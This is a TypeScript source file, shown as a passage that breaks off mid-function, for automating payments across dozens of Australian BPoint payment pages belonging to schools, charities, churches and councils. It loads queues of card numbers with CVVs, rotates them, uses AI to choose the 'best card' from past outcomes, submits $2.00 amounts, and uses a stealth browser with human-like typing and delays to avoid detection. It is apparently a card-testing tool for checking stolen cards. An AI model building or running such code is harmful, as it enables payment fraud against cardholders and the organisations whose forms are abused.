import type { Page } from 'playwright';
import * as fs from 'fs';
import * as path from 'path';
import { fileURLToPath, pathToFileURL } from 'url';
import { launchStealthBrowser, setProxyEnabled, humanizeMouse } from './browser.js';
import { validateBPointURL } from './bpoint_common.js';
import {
  isAIEnabled, getAIModel,
  classifyUnknownFields, detectOutcomeFromText, suggestErrorCorrection,
  suggestBestCard, recordCardOutcome, analyzePageStructure,
  type FieldInfo, type AIOutcome,
} from './ai_helper.js';
import { lookupBin, extractBin } from './bin_lookup.js';
import { capCardholderName, extractCardsFromText } from './checkout_helpers.js';

// --- Configuration & Paths ---
const currentDir = path.dirname(fileURLToPath(import.meta.url));
const rootDir = path.resolve(currentDir, '..');
const dataDir = path.join(rootDir, 'data');
const resultsDir = path.join(rootDir, 'results', 'bpoint');
const debugDir = path.join(rootDir, 'logs', 'debug', 'bpoint');
const screenshotsDir = path.join(rootDir, 'screenshots', 'bpoint');

// Ensure dirs exist
[dataDir, resultsDir, debugDir, screenshotsDir].forEach(d => {
  if (!fs.existsSync(d)) fs.mkdirSync(d, { recursive: true });
});

const resultsFile = path.join(resultsDir, 'bpoint_results.json');
const statusFile = path.join(dataDir, 'bpoint_status.json');

// --- BPoint Page Configurations ---
interface BPointPageConfig {
  id: number;
  organisation: string;
  url: string;
  fields: string[];
  hasCardFields: boolean;
  hasRefNumber: boolean;
  hasBiller: boolean;
  hasEmail: boolean;
  hasAmount: boolean;
  fillValues?: Record<string, string>;
}

// Parse a markdown table into an array of cell maps.
function parseMarkdownTable(content: string): Record<string, string>[] {
  const rows: Record<string, string>[] = [];
  const lines = content.split('\n').filter(l => l.trim().startsWith('|'));
  let header: string[] | null = null;
  for (const raw of lines) {
    const line = raw.trim();
    if (line.includes('---') || line.startsWith('|---')) continue;
    const cols = line.split('|').map(c => c.trim()).filter(c => c.length > 0);
    if (cols.length === 0) continue;
    if (header === null) {
      header = cols.map(h => h.toLowerCase().replace(/[^a-z0-9]/g, ''));
      continue;
    }
    if (cols.length < header.length) continue;
    const row: Record<string, string> = {};
    for (let i = 0; i < header.length; i++) {
      row[header[i]] = cols[i] || '';
    }
    rows.push(row);
  }
  return rows;
}

function parseYesNo(value: string | undefined): boolean | undefined {
  if (!value) return undefined;
  const v = value.trim().toLowerCase();
  if (v === 'yes' || v === 'true' || v === '1') return true;
  if (v === 'no' || v === 'false' || v === '0') return false;
  return undefined;
}

function parseFieldsCell(cell: string): string[] {
  return cell.split(',').map(f => f.trim()).filter(f => f);
}

function mergeFields(a: string[], b: string[]): string[] {
  const set = new Set<string>();
  for (const f of a) set.add(f);
  for (const f of b) set.add(f);
  return Array.from(set);
}

function deriveFlagsFromFields(fields: string[]) {
  const fieldsLower = fields.join(' ').toLowerCase();
  return {
    hasBiller: billerKeywords.some(k => fieldsLower.includes(k)),
    hasRef: refKeywords.some(k => fieldsLower.includes(k)),
    hasEmail: emailKeywords.some(k => fieldsLower.includes(k)),
    hasAmount: amountKeywords.some(k => fieldsLower.includes(k)),
    hasCard: cardKeywords.some(k => fieldsLower.includes(k)),
  };
}

// Parse all BPoint URLs from the markdown research files and derive page logic
function parseBPointPages(): BPointPageConfig[] {
  const files = [
    'All 74 BPoint Payment Pages — URLs and Fields.md',
    'BPoint Pages — WITH Biller Code.md',
    'BPoint Pages — WITHOUT Biller Code.md',
    'BPoint Pages — WITH Email Field.md',
    'BPoint Pages — WITHOUT Email Field.md',
    'BPoint Pages — WITH Reference Number.md',
    'BPoint Pages — WITHOUT Reference Number.md',
    'BPoint Pages — WITHOUT Biller Code AND WITHOUT Reference Number.md',
    'BPoint Payment Pages — Additional Discovery.md',
    'Field Verification — 117 New BPoint Payment Pages.md',
    'Verified BPoint Payment Pages.md',
  ];

  const pageMap = new Map<string, BPointPageConfig>();

  for (const file of files) {
    const mdPath = path.join(rootDir, 'bpoint', file);
    if (!fs.existsSync(mdPath)) {
      log(`Could not find BPoint pages file: ${mdPath}`, 'warning');
      continue;
    }
    const content = fs.readFileSync(mdPath, 'utf-8');
    const rows = parseMarkdownTable(content);
    for (const row of rows) {
      const url = row['url'];
      if (!url || !url.startsWith('http')) continue;
      const existing = pageMap.get(url);
      const rowFields = parseFieldsCell(row['fieldspresent'] || row['fields'] || '');
      const fields = existing ? mergeFields(existing.fields, rowFields) : rowFields;
      const derived = deriveFlagsFromFields(fields);
      const hasBiller = parseYesNo(row['billercode']) ?? existing?.hasBiller ?? derived.hasBiller;
      const hasRef = parseYesNo(row['ref']) ?? parseYesNo(row['refnumber']) ?? parseYesNo(row['ref#']) ?? existing?.hasRefNumber ?? derived.hasRef;
      const hasEmail = parseYesNo(row['email']) ?? parseYesNo(row['emailfield']) ?? existing?.hasEmail ?? derived.hasEmail;
      const hasCard = parseYesNo(row['cardfields']) ?? parseYesNo(row['card']) ?? existing?.hasCardFields ?? derived.hasCard;
      const hasAmount = existing?.hasAmount ?? derived.hasAmount;
      const organisation = row['organisation'] || row['organization'] || row['org'] || existing?.organisation || 'Unknown';
      pageMap.set(url, {
        id: 0, // assigned after merge
        organisation,
        url,
        fields,
        hasCardFields: hasCard,
        hasRefNumber: hasRef,
        hasBiller,
        hasEmail,
        hasAmount,
        fillValues: buildFillValues(fields),
      });
    }
  }

  const pages = Array.from(pageMap.values());
  for (let i = 0; i < pages.length; i++) {
    pages[i].id = i + 1;
  }
  return pages;
}

// Field classification keywords (same logic as Python split_bpoint_pages.py)
const billerKeywords = ['biller'];
const refKeywords = ['reference', 'crn', 'account', 'invoice', 'serial', 'assessment', 'membership', 'registration', 'debtor', 'application', 'infringement', 'patient', 'student', 'client'];
const emailKeywords = ['email'];
const amountKeywords = ['amount', 'fee', 'payment amount'];
const cardKeywords = ['card number', 'expiry', 'cvn', 'cvv', 'cvc', 'cardholder'];

function buildFillValues(fields: string[]): Record<string, string> {
  const fillValues: Record<string, string> = {};
  const map = normalizeFieldMap();
  const used = new Set<string>();
  for (const raw of fields) {
    const key = normalizeFieldName(raw);
    if (used.has(key)) continue;
    used.add(key);
    const value = map[key];
    if (value !== undefined) fillValues[key] = value;
  }
  return fillValues;
}

function normalizeFieldName(raw: string): string {
  const lower = raw.toLowerCase().replace(/[^a-z0-9]+/g, '');
  const aliases: Record<string, string> = {
    // Biller / reference
    billercode: 'billerCode',
    bpaysreference: 'bpayReference',
    bpayreference: 'bpayReference',
    bpaycustomerreferencenumber: 'bpayReference',
    customerreferencenumber: 'referenceNumber',
    referencenumber: 'referenceNumber',
    reference: 'referenceNumber',
    reference1: 'referenceNumber',
    reference2: 'reference2',
    reference3: 'reference3',
    ref: 'referenceNumber',
    ref1: 'referenceNumber',
    ref2: 'reference2',
    ref3: 'reference3',
    crn: 'referenceNumber',
    studentcrn: 'referenceNumber',
    customercrn: 'referenceNumber',
    customercrn2: 'reference2',
    customercrn3: 'reference3',
    account: 'accountCode',
    accountcode: 'accountCode',
    accountnumber: 'accountCode',
    accountno: 'accountCode',
    billnumber: 'invoiceNumber',
    invoice: 'invoiceNumber',
    invoiceno: 'invoiceNumber',
    invoicenumber: 'invoiceNumber',
    descriptioninvoicenostudentname: 'reason',
    serial: 'serialNumber',
    serialnumber: 'serialNumber',
    assessment: 'accountCode',
    assessmentnumber: 'accountCode',
    assessmentreferencenumber: 'referenceNumber',
    notice: 'invoiceNumber',
    noticenumber: 'invoiceNumber',
    membership: 'membershipNumber',
    membershipnumber: 'membershipNumber',
    member: 'membershipNumber',
    debtor: 'debtorNumber',
    debtornumber: 'debtorNumber',
    application: 'applicationNumber',
    applicationnumber: 'applicationNumber',
    family: 'familyCode',
    familycode: 'familyCode',
    familyname: 'familyName',
    // Personal
    name: 'fullName',
    fullname: 'fullName',
    enteryourfullname: 'fullName',
    studentsfullname: 'studentName',
    surnamefirstname: 'fullName',
    surnamefirst: 'fullName',
    firstname: 'firstName',
    givenname: 'firstName',
    lastname: 'surname',
    surname: 'surname',
    payer: 'fullName',
    payername: 'fullName',
    applicant: 'fullName',
    applicantname: 'fullName',
    customer: 'customerName',
    client: 'clientName',
    clientname: 'clientName',
    membername: 'fullName',
    debtorname: 'fullName',
    parent: 'fullName',
    parentname: 'fullName',
    father: 'fullName',
    mother: 'fullName',
    guardian: 'fullName',
    child: 'childName',
    childname: 'childName',
    childsname: 'childName',
    childsnameandsurname: 'childName',
    childnameandsurname: 'childName',
    student: 'studentName',
    studentname: 'studentName',
    studentnumber: 'studentName',
    studentreferencenumber: 'studentName',
    studentyear: 'reason',
    school: 'reason',
    class: 'reason',
    ratepayer: 'fullName',
    contactname: 'fullName',
    company: 'organisation',
    companyname: 'organisation',
    businessname: 'organisation',
    // Contact
    email: 'email',
    emailaddress: 'email',
    emailaddressfortaxreceipt: 'email',
    e: 'email',
    phone: 'phone',
    phonenumber: 'phone',
    phoneno: 'phone',
    phoneemail: 'phone',
    phoneemailaddress: 'phone',
    mobilenumber: 'phone',
    mobilephone: 'phone',
    telephone: 'phone',
    contactnumber: 'phone',
    contactphoneno: 'phone',
    contactphonenumber: 'phone',
    homephone: 'phone',
    mobile: 'phone',
    contact: 'phone',
    // Address
    address: 'address',
    addressofproperty: 'address',
    propertyaddress: 'address',
    postaladdress: 'address',
    mailaddress: 'address',
    street: 'address',
    addressline1: 'address',
    addressline2: 'addressLine2',
    suburb: 'suburb',
    state: 'state',
    postcode: 'postcode',
    country: 'country',
    // Payment
    amount: 'amount',
    amountaud: 'amount',
    amountaudvalue: 'amount',
    fee: 'amount',
    paymentamount: 'amount',
    additionalpayment: 'amount',
    surcharge: 'amount',
    totalamount: 'amount',
    // Dates
    date: 'date',
    dateofbirth: 'dob',
    dateofbirthddmmyy: 'dob',
    dob: 'dob',
    day: 'date',
    month: 'date',
    year: 'date',
    wedding: 'wedding',
    bridalpartyandweddingdate: 'wedding',
    // Other
    facility: 'facility',
    reason: 'reason',
    reasonfordonation: 'reason',
    purpose: 'reason',
    purposeofpayment: 'reason',
    description: 'reason',
    descriptionofpayment: 'reason',
    activity: 'reason',
    nameofevent: 'reason',
    eventlocationanddate: 'reason',
    donationtype: 'reason',
    nameofsacrament: 'reason',
    childcarefees: 'amount',
    bondmoney: 'amount',
    hospital: 'hospital',
    organisation: 'organisation',
    capacity: 'capacity',
    infringement: 'infringementNumber',
    infringementnumber: 'infringementNumber',
    ticket: 'infringementNumber',
    ticketno: 'infringementNumber',
    planned: 'plannedGivingNumber',
    plannedgiving: 'plannedGivingNumber',
    plannedgivingnumber: 'plannedGivingNumber',
    plannedgivingenvelopeno: 'plannedGivingNumber',
    giving: 'plannedGivingNumber',
    givername: 'fullName',
    registration: 'registrationNumber',
    registrationnumber: 'registrationNumber',
    licence: 'licence',
    licencereference: 'licence',
    selectyourpaymentoption: 'paymentOption',
  };
  return aliases[lower] || lower;
}

function normalizeFieldMap(): Record<string, string> {
  return {
    billerCode: TEST_DATA.billerCode,
    bpayReference: TEST_DATA.bpayReference,
    referenceNumber: TEST_DATA.referenceNumber,
    reference2: TEST_DATA.reference2,
    reference3: TEST_DATA.reference3,
    accountCode: TEST_DATA.accountCode,
    invoiceNumber: TEST_DATA.invoiceNumber,
    serialNumber: TEST_DATA.serialNumber,
    membershipNumber: TEST_DATA.membershipNumber,
    debtorNumber: TEST_DATA.debtorNumber,
    applicationNumber: TEST_DATA.applicationNumber,
    familyCode: TEST_DATA.familyCode,
    familyName: TEST_DATA.familyName,
    studentName: TEST_DATA.studentName,
    customerName: TEST_DATA.customerName,
    clientName: TEST_DATA.clientName,
    fullName: TEST_DATA.fullName,
    firstName: TEST_DATA.firstName,
    surname: TEST_DATA.surname,
    childName: TEST_DATA.childName,
    email: TEST_DATA.email,
    phone: TEST_DATA.phone,
    amount: TEST_DATA.amount,
    facility: TEST_DATA.facility,
    reason: TEST_DATA.reason,
    address: TEST_DATA.address,
    addressLine2: TEST_DATA.address,
    suburb: TEST_DATA.suburb,
    state: TEST_DATA.state,
    postcode: TEST_DATA.postcode,
    country: TEST_DATA.country,
    organisation: TEST_DATA.organisation,
    hospital: TEST_DATA.hospital,
    dob: TEST_DATA.dob,
    date: TEST_DATA.date,
    wedding: TEST_DATA.wedding,
    plannedGivingNumber: TEST_DATA.plannedGivingNumber,
    infringementNumber: TEST_DATA.infringementNumber,
    registrationNumber: TEST_DATA.registrationNumber,
    capacity: TEST_DATA.capacity,
    licence: TEST_DATA.licence,
    paymentOption: TEST_DATA.paymentOption,
    genericCode: TEST_DATA.genericCode,
  };
}

// Test data for form filling
const TEST_DATA = {
  billerCode: '12345',
  referenceNumber: '1234567890',
  reference2: '1234567891',
  reference3: '1234567892',
  bpayReference: '9876543210',
  clientName: 'John Smith',
  fullName: 'John Smith',
  customerName: 'John Smith',
  firstName: 'John',
  surname: 'Smith',
  familyName: 'Smith',
  childName: 'Test Child',
  email: 'john.smith@example.com',
  phone: '0412345678',
  amount: '2.00',
  facility: 'Test Facility',
  invoiceNumber: 'INV001',
  accountCode: 'ACC001',
  studentName: 'Jane Smith',
  familyCode: 'FAM001',
  membershipNumber: 'MEM001',
  debtorNumber: 'DEB001',
  applicationNumber: 'APP001',
  serialNumber: 'SN001',
  address: '123 Test Street',
  addressLine2: 'Sydney',
  suburb: 'Sydney',
  state: 'NSW',
  postcode: '2000',
  country: 'Australia',
  reason: 'Test donation',
  organisation: 'Test Organisation',
  hospital: 'Test Hospital',
  dob: '01011990',
  date: '01/01/2025',
  wedding: 'Test Wedding 01/01/2025',
  plannedGivingNumber: '12345',
  infringementNumber: '12345678',
  registrationNumber: 'REG123456',
  capacity: 'Spectator',
  licence: 'LIC123456',
  paymentOption: 'Card',
  genericCode: '12345',
  cardholderName: 'John Smith',
  expiryMonth: '12',
  expiryYear: '27',
  cvv: '123',
};

// Build per-page values, overriding defaults with markdown-derived values and URL query params
function getPageValues(config: BPointPageConfig): Record<string, string> {
  const values: Record<string, string> = { ...TEST_DATA };
  if (config.fillValues) {
    Object.assign(values, config.fillValues);
  }
  try {
    const url = new URL(config.url);
    const getParam = (keys: string[]) => {
      for (const k of keys) {
        const v = url.searchParams.get(k);
        if (v) return v;
      }
      return '';
    };
    const biller = getParam(['billercode', 'BillerCode', 'BILLERCODE', 'biller']);
    if (biller) values.billerCode = biller;
    const amount = getParam(['amount', 'Amount', 'AMOUNT']);
    if (amount) values.amount = amount;
    const ref1 = getParam(['ref1', 'Reference1', 'reference', 'ref']);
    if (ref1) values.referenceNumber = ref1;
    const ref2 = getParam(['ref2', 'Reference2']);
    if (ref2) values.reference2 = ref2;
    const ref3 = getParam(['ref3', 'Reference3']);
    if (ref3) values.reference3 = ref3;
    const invoice = getParam(['invoice', 'Invoice']);
    if (invoice) values.invoiceNumber = invoice;
    const account = getParam(['account', 'Account']);
    if (account) values.accountCode = account;
    const student = getParam(['student', 'Student']);
    if (student) values.studentName = student;
    const membership = getParam(['membership', 'Membership']);
    if (membership) values.membershipNumber = membership;
  } catch {}
  return values;
}

// Card pool — loaded from bpoint/cards_queue.txt by default.
// Queue format: name|number|mm|yy|cvv
// Fallback to BPOINT_CARD_CSV (card_number,expiry,CVV).
interface CardData {
  number: string;
  holderName: string;
  expiryMonth: string;
  expiryYear: string;
  cvv: string;
}

function loadCardQueue(): CardData[] {
  const queuePath = process.env.BPOINT_CARDS_QUEUE
    ? path.resolve(process.env.BPOINT_CARDS_QUEUE)
    : path.join(rootDir, 'bpoint', 'cards_queue.txt');
  if (!fs.existsSync(queuePath)) {
    return [];
  }
  const content = fs.readFileSync(queuePath, 'utf-8').trim();
  const lines = content.split('\n').filter(l => l.trim());
  const pool: CardData[] = [];
  for (const line of lines) {
    const trimmed = line.trim();
    if (!trimmed || trimmed.startsWith('#')) continue;

    // Fast path: strict pipe format name|number|mm|yy|cvv (part 2 must be the PAN)
    const parts = trimmed.split('|').map(p => p.trim());
    const strictNumber = parts.length >= 4 ? parts[1].replace(/\s/g, '') : '';
    if (parts.length >= 4 && /^\d{13,19}$/.test(strictNumber)) {
      const [holderName, , expiryMonth, expiryYear, cvv = ''] = parts;
      pool.push({
        number: strictNumber,
        holderName: capCardholderName(holderName) || process.env.BPOINT_CARD_HOLDER || 'John Smith',
        expiryMonth: expiryMonth.padStart(2, '0'),
        expiryYear: expiryYear.length >= 4 ? expiryYear.slice(2) : expiryYear,
        cvv,
      });
      continue;
    }

    // Any-text fallback: auto-extract card(s) from the line
    for (const c of extractCardsFromText(trimmed)) {
      pool.push({
        number: c.card_number,
        holderName: c.cardholder_name || process.env.BPOINT_CARD_HOLDER || 'John Smith',
        expiryMonth: c.expiry_month,
        expiryYear: c.expiry_year,
        cvv: c.cvv,
      });
    }
  }
  log(`Loaded ${pool.length} cards from queue ${queuePath}`, 'info');
  return pool;
}

function loadCardPool(): CardData[] {
  // Prefer pipe-delimited cards queue
  let pool = loadCardQueue();
  if (pool.length > 0) return pool;

  // Legacy CSV fallback
  const csvPath = process.env.BPOINT_CARD_CSV
    ? path.resolve(process.env.BPOINT_CARD_CSV)
    : '';
  if (!csvPath || !fs.existsSync(csvPath)) {
    log('No BPOINT_CARDS_QUEUE, BPOINT_CARD_CSV, or explicit card provided; skipping live cards', 'warning');
    return [];
  }
  const content = fs.readFileSync(csvPath, 'utf-8').trim();
  const lines = content.split('\n').filter(l => l.trim());
  pool = [];
  for (const line of lines) {
    const parts = line.split(',').map(p => p.trim());
    if (parts.length < 3) continue;
    const number = parts[0].replace(/\s/g, '');
    const expiry = parts[1];
    const cvv = parts[2];
    const expiryParts = expiry.split('/');
    if (expiryParts.length !== 2) continue;
    const expiryMonth = expiryParts[0].padStart(2, '0');
    let expiryYear = expiryParts[1];
    if (expiryYear.length === 4) expiryYear = expiryYear.slice(2);
    pool.push({ number, holderName: process.env.BPOINT_CARD_HOLDER || 'John Smith', expiryMonth, expiryYear, cvv });
  }
  log(`Loaded ${pool.length} cards from CSV`, 'info');
  return pool;
}

function parseArg(flag: string): string {
  const prefixed = process.argv.find(a => a.startsWith(`${flag}=`));
  if (prefixed) return prefixed.split('=').slice(1).join('=');
  const idx = process.argv.indexOf(flag);
  if (idx !== -1 && process.argv[idx + 1]) return process.argv[idx + 1];
  return '';
}

// Make cards queue CLI flag visible to loadCardPool before it runs
const cardsQueueArg = parseArg('--cards-queue') || process.env.BPOINT_CARDS_QUEUE || '';
if (cardsQueueArg) process.env.BPOINT_CARDS_QUEUE = cardsQueueArg;

const CARD_POOL = loadCardPool();

// Runtime config aligned with bpoint_checkout.py
const RUNTIME = {
  headless: process.env.BPOINT_HEADLESS !== 'false',
  dryRun: process.env.BPOINT_DRY_RUN === 'true' || process.argv.includes('--dry-run'),
  visible: process.argv.includes('--visible'),
  cardsQueue: cardsQueueArg,
  cardNumber: process.env.BPOINT_CARD_NUMBER || '',
  cardExpiry: process.env.BPOINT_CARD_EXPIRY || '',
  cardCvv: process.env.BPOINT_CARD_CVV || '',
  cardHolder: process.env.BPOINT_CARD_HOLDER || 'John Smith',
};

// Current card index (rotates through pool)
let currentCardIndex = 0;

// Get the current card from the pool
function getCurrentCard(): CardData {
  if (CARD_POOL.length === 0) {
    if (RUNTIME.cardNumber && RUNTIME.cardExpiry && RUNTIME.cardCvv) {
      const [month, year] = RUNTIME.cardExpiry.split('/');
      if (month && year) {
        return {
          number: RUNTIME.cardNumber.replace(/\s/g, ''),
          holderName: RUNTIME.cardHolder,
          expiryMonth: month.padStart(2, '0'),
          expiryYear: year.length === 4 ? year.slice(2) : year,
          cvv: RUNTIME.cardCvv,
        };
      }
    }
    throw new Error('No card configured. Set BPOINT_CARDS_QUEUE, BPOINT_CARD_CSV, or BPOINT_CARD_NUMBER/BPOINT_CARD_EXPIRY/BPOINT_CARD_CVV.');
  }
  return CARD_POOL[currentCardIndex % CARD_POOL.length];
}

/**
 * AI-enhanced card selection. Asks AI to pick the best card based on past performance.
 * Falls back to round-robin if AI is unavailable.
 */
async function smartSelectCard(pageId: number, organisation: string): Promise<CardData> {
  if (CARD_POOL.length === 0) {
    return getCurrentCard();
  }

  if (isAIEnabled() && CARD_POOL.length > 1) {
    try {
      const availableCards = CARD_POOL.map((c, i) => ({ last4: c.number.slice(-4), index: i }));
      const suggestion = await suggestBestCard(availableCards, pageId, organisation);
      if (suggestion) {
        log(`[AI] Smart card selection: card ****${CARD_POOL[suggestion.cardIndex].number.slice(-4)} — ${suggestion.reasoning}`, 'success');
        currentCardIndex = suggestion.cardIndex;
        return CARD_POOL[suggestion.cardIndex];
      }
    } catch (e: any) {
      log(`[AI] Smart card selection failed: ${e.message}`, 'debug');
    }
  }

  // Fallback: round-robin
  return CARD_POOL[currentCardIndex % CARD_POOL.length];
}

// Detect card type from number — Visa starts with 4, MasterCard starts with 5 or 2
function detectCardType(number: string): 'visa' | 'mastercard' {
  const cleaned = number.replace(/\s/g, '');
  if (cleaned.startsWith('4')) return 'visa';
  if (cleaned.startsWith('5') || cleaned.startsWith('2')) return 'mastercard';
  return 'visa';
}

// --- Logging ---
function log(msg: string, level: 'info' | 'success' | 'error' | 'warning' | 'debug' = 'info') {
  const ts = new Date().toLocaleTimeString();
  const prefix = { info: 'ℹ', success: '✓', error: '✗', warning: '⚠', debug: '·' }[level];
  const line = `[${ts}] [BPOINT] ${prefix} ${msg}`;
  console.log(line);
  // Skip file write for debug level to reduce I/O overhead
  if (level === 'debug') return;
  // Also write to status file
  try {
    const status = fs.existsSync(statusFile) ? JSON.parse(fs.readFileSync(statusFile, 'utf-8')) : { logs: [] };
    status.logs = (status.logs || []).concat(line).slice(-200);
    status.timestamp = new Date().toISOString();
    safeWrite(statusFile, status);
  } catch {}
}

function safeWrite(filePath: string, data: any) {
  try {
    const dir = path.dirname(filePath);
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(filePath, JSON.stringify(data, null, 2));
  } catch (e: any) {
    log(`Failed to write ${filePath}: ${e.message}`, 'error');
  }
}

// --- Form Filling Helpers ---

// Random delay between actions to appear more human-like
function randomDelay(min = 200, max = 800): Promise<void> {
  const ms = min + Math.floor(Math.random() * (max - min));
  return new Promise(r => setTimeout(r, ms));
}

// Human-like typing for sensitive fields (card number, CVV, etc.)
async function tryTypeField(ctx: any, selectors: string[], value: string, label: string): Promise<boolean> {
  for (const sel of selectors) {
    try {
      const el = ctx.locator(sel).first();
      if (await el.isVisible({ timeout: 300 })) {
        await el.click();
        await el.fill('');
        await el.type(value, { delay: 50 + Math.floor(Math.random() * 80) });
        log(`Typed ${label} (selector: ${sel})`, 'debug');
        return true;
      }
    } catch {}
  }
  return false;
}

async function tryFillField(ctx: any, selectors: string[], value: string, label: string): Promise<boolean> {
  for (const sel of selectors) {
    try {
      const el = ctx.locator(sel).first();
      if (await el.isVisible({ timeout: 300 })) {
        await el.fill(value);
        log(`Filled ${label} (selector: ${sel})`, 'debug');
        return true;
      }
    } catch {}
  }
  return false;
}

async function tryFillSelect(ctx: any, selectors: string[], value: string, label: string): Promise<boolean> {
  for (const sel of selectors) {
    try {
      const el = ctx.locator(sel).first();
      if (await el.isVisible({ timeout: 300 })) {
        await el.selectOption({ value }).catch(() =>
          el.selectOption({ label: value.padStart(2, '0') })
        );
        log(`Selected ${label} (selector: ${sel})`, 'debug');
        return true;
      }
    } catch {}
  }
  return false;
}

async function tryClickButton(ctx: any, selectors: string[], label: string, timeout = 15000): Promise<boolean> {
  const start = Date.now();
  while (Date.now() - start < timeout) {
    for (const sel of selectors) {
      try {
        const el = ctx.locator(sel).first();
        if (await el.isVisible({ timeout: 500 })) {
          await el.click();
          log(`Clicked ${label} (selector: ${sel})`, 'debug');
          return true;
        }
      } catch {}
    }
    await ctx.waitForTimeout?.(1000) ?? new Promise(r => setTimeout(r, 1000));
  }
  // Fallback: case-insensitive text match using Playwright text selector
  try {
    const textLocator = ctx.locator(`text=/${label}/i`).first();
    if (await textLocator.isVisible({ timeout: 3000 })) {
      await textLocator.click();
      log(`Clicked ${label} (text fallback)`, 'debug');
      return true;
    }
  } catch {}
  // Final fallback: partial text match
  try {
    const textLocator = ctx.locator(`text=${label}`).first();
    if (await textLocator.isVisible({ timeout: 1000 })) {
      await textLocator.click();
      log(`Clicked ${label} (partial text)`, 'debug');
      return true;
    }
  } catch {}
  return false;
}

// Find the form context — either main page or an iframe
async function findFormContext(page: Page): Promise<{ ctx: any; name: string }> {
  // Check main page for any input fields (including select and textarea)
  try {
    const mainInputs = await page.locator('input[type="text"], input[type="tel"], input[type="email"], input[type="number"], select, textarea').count();
    if (mainInputs > 0) {
      return { ctx: page, name: 'main' };
    }
  } catch {}

  // Check iframes (BPoint loads form in iframe)
  for (let attempt = 0; attempt < 15; attempt++) {
    const frames = page.frames();
    for (const frame of frames) {
      if (frame === page.mainFrame()) continue;
      try {
        const frameInputs = await frame.locator('input').count();
        if (frameInputs > 0) {
          const frameUrl = frame.url();
          const isBpoint = frameUrl.includes('bpoint');
          log(`Form found in iframe (${isBpoint ? 'bpoint' : 'other'}): ${frameUrl}`, 'debug');
          return { ctx: frame, name: `iframe(${isBpoint ? 'bpoint' : 'other'})` };
        }
      } catch {}
    }
    await page.waitForTimeout(2000);
  }

  return { ctx: page, name: 'main' }; // Fallback to main page
}

// Fill form fields based on the page config
async function fillFormFields(page: Page, config: BPointPageConfig): Promise<{ filled: string[]; missed: string[] }> {
  const filled: string[] = [];
  const missed: string[] = [];
  const pageValues = getPageValues(config);

  // Find the form context (main page or iframe)
  const { ctx, name: ctxName } = await findFormContext(page);
  log(`Form context: ${ctxName}`, 'debug');

  // BPoint pages use generic IDs: #CRN1, #CRN2 for reference fields
  // Strategy: fill visible text inputs by position, then fill card fields if needed

  // Fill #CRN1 and #CRN2 (BPoint reference number fields) only if page expects a reference
  if (config.hasRefNumber) {
    const crn1Filled = await tryFillField(ctx, ['#CRN1', '#crn1'], pageValues.referenceNumber || pageValues.bpayReference, 'CRN1');
    const crn2Filled = await tryFillField(ctx, ['#CRN2', '#crn2'], pageValues.bpayReference, 'CRN2');
    if (crn1Filled) filled.push('CRN1');
    if (crn2Filled) filled.push('CRN2');
  }

  // Fill email if the page expects one
  if (config.hasEmail) {
    const emailFilled = await tryFillField(ctx, ['#EmailAddress', 'input[type="email"]'], pageValues.email, 'Email');
    if (emailFilled) filled.push('Email');
  }

  // Fill mobile if the field exists (many pages request contact numbers)
  const mobileFilled = await tryFillField(ctx, ['#MobileNumber', 'input[type="tel"]'], pageValues.phone, 'Mobile');
  if (mobileFilled) filled.push('Mobile');

  // Fill amount if the page expects one
  if (config.hasAmount) {
    const amountFilled = await tryFillField(ctx, [
      '#Amount', '#amount', 'input[id*="amount" i]', 'input[name*="amount" i]',
      'input[placeholder*="amount" i]',
    ], pageValues.amount, 'Amount');
    if (amountFilled) filled.push('Amount');
  }

  // Helper to pick a value from pageValues or fallback to a default
  const pick = (key: string, fallback: string) => pageValues[key] || fallback;

  // Dynamic field detection — scan all visible inputs and classify them
  try {
    const allInputs = await ctx.locator('input[type="text"], input[type="tel"], input[type="email"], input[type="number"], select, textarea').all();
    for (let i = 0; i < allInputs.length; i++) {
      try {
        const isVisible = await allInputs[i].isVisible({ timeout: 200 }).catch(() => false);
        if (!isVisible) continue;
        const currentVal = await allInputs[i].inputValue().catch(() => '');
        if (currentVal !== '') continue; // Skip already-filled fields

        const placeholder = await allInputs[i].getAttribute('placeholder') || '';
        const name = await allInputs[i].getAttribute('name') || '';
        const id = await allInputs[i].getAttribute('id') || '';
        const type = await allInputs[i].getAttribute('type') || '';
        const lower = (placeholder + ' ' + name + ' ' + id).toLowerCase();

        // Skip card-related fields (handled by fillCardFields)
        if (lower.includes('cardnumber') || lower.includes('card_number') || lower.includes('cvn') ||
            lower.includes('cvv') || lower.includes('cvc') || lower.includes('expirymonth') ||
            lower.includes('expiryyear') || lower.includes('cardholder') || lower.includes('nameoncard')) continue;

        // Skip hidden/system fields
        if (type === 'hidden') continue;

        // Classify and fill based on field purpose
        let value = '';
        let label = '';

        if (lower.includes('email') || lower.includes('e-mail')) {
          value = pageValues.email; label = 'Email';
        } else if (lower.includes('phone') || lower.includes('mobile') || lower.includes('tel') || lower.includes('contact number')) {
          value = pageValues.phone; label = 'Phone';
        } else if (lower.includes('amount') || lower.includes('payment amount') || lower.includes('fee')) {
          value = pageValues.amount; label = 'Amount';
        } else if (lower.includes('biller')) {
          value = pageValues.billerCode; label = 'Biller Code';
        } else if (lower.includes('reference') || lower.includes('ref') || lower.includes('crn') || lower.includes('assessment')) {
          value = pageValues.referenceNumber; label = 'Reference';
        } else if (lower.includes('bpay')) {
          value = pageValues.bpayReference; label = 'BPAY Ref';
        } else if (lower.includes('invoice')) {
          value = pageValues.invoiceNumber; label = 'Invoice';
        } else if (lower.includes('account')) {
          value = pageValues.accountCode; label = 'Account';
        } else if (lower.includes('serial')) {
          value = pageValues.serialNumber; label = 'Serial';
        } else if (lower.includes('membership')) {
          value = pageValues.membershipNumber; label = 'Membership';
        } else if (lower.includes('family') || lower.includes('familycode')) {
          value = pageValues.familyCode; label = 'Family Code';
        } else if (lower.includes('debtor')) {
          value = pageValues.debtorNumber; label = 'Debtor';
        } else if (lower.includes('application')) {
          value = pageValues.applicationNumber; label = 'Application';
        } else if (lower.includes('student') || lower.includes('pupil')) {
          value = pageValues.studentName; label = 'Student';
        } else if (lower.includes('surname') || lower.includes('lastname') || lower.includes('last_name') || lower.includes('familyname') || lower.includes('family_name')) {
          value = pageValues.surname; label = 'Surname';
        } else if (lower.includes('firstname') || lower.includes('first_name') || lower.includes('givenname')) {
          value = pageValues.firstName; label = 'First Name';
        } else if (lower.includes('reason') || lower.includes('description') || lower.includes('activity') || lower.includes('event') || lower.includes('sacrament') || lower.includes('purpose') || lower.includes('donation')) {
          value = pageValues.reason; label = 'Description';
